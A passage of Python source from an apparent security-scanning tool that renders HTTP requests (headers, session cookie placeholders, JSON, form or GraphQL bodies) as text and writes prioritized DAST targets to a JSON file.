    for k, v in (req.get("headers") or {}).items():
        lines.append(f"{k}: {v}")
    ck = dict(req.get("cookies") or {})
    if auth.get("required"):
        lines.append("Cookie: {{session." + (auth.get("as") or "user_a") + "}}" + ("; " + "; ".join(f"{k}={v}" for k, v in ck.items()) if ck else ""))
    elif ck:
        lines.append("Cookie: " + "; ".join(f"{k}={v}" for k, v in ck.items()))
    body = ""
    if req.get("graphql"):
        body = json.dumps({"query": req["graphql"]["query_template"]}, ensure_ascii=False)
    elif req.get("json"):
        body = json.dumps(req["json"], ensure_ascii=False)
    elif req.get("form"):
        body = urlencode(req["form"])
    elif req.get("files"):
        body = "(multipart: " + ", ".join(req["files"]) + ")"
    if req.get("content_type") and body:
        lines.append(f"Content-Type: {req['content_type']}")
    return "\n".join(lines) + "\n\n" + body


def write_dast(out_dir: Path, g, findings, cands, priorities=("P1", "P2"), name="dast_targets.json") -> dict:
    doc = _Builder(g, findings, cands, priorities).build()
    write_json(out_dir / name, doc)
    return doc["summary"]
